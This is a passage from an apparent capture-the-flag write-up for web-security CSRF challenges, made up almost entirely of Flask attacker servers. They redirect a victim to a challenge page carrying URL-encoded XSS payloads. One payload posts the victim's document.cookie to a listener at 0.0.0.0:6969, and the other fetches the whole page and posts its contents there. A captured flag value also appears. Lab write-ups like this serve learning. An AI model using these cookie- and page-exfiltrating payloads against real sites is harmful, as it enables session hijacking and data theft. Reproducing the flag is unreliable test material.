from urllib.parse import quote

  
  

app = flask.Flask(__name__)

  

@app.route("/", methods=["GET"])

def challenge_get():

    raw_xss = "<script>fetch('http://0.0.0.0:6969', { method: 'POST', mode: 'no-cors', body: document.cookie });</script>"

    encoded_xss = quote(raw_xss)

    return f"""

    <!DOCTYPE html>

    <html>

    <body>

        <script>

            window.location.replace("http://challenge.localhost/ephemeral?msg={encoded_xss}");

        </script>

    </body>

    </html>

    """

  

app.config['SERVER_NAME'] = f"hacker.localhost:1337"

app.run("hacker.localhost", 1337)
```

```
auth=admin|.QX5kzMzwSM3QDN3EzW}
```

##### CSRF 5
I can fetch the whole page, not just the cookies. Because I can't just fetch the cookies.

```
import flask

from urllib.parse import quote

  
  

app = flask.Flask(__name__)

  

@app.route("/", methods=["GET"])

def challenge_get():

    raw_xss = "<script> fetch('./').then(r=>r.text()).then(d=>fetch('http://0.0.0.0:6969',{method:'POST',headers:{'Content-Type':'text/plain'},body:d})).catch(e=>console.error(e)); </script>"

    encoded_xss = quote(raw_xss)

    return f"""

    <!DOCTYPE html>

    <html>

    <body>

        <script>

            window.location.replace("http://challenge.localhost/ephemeral?msg={encoded_xss}");

        </script>

    </body>

    </html>

    """

  

app.config['SERVER_NAME'] = f"hacker.localhost:1337"

app.run("hacker.localhost", 1337)
```

FINISHED WEB SECURITY!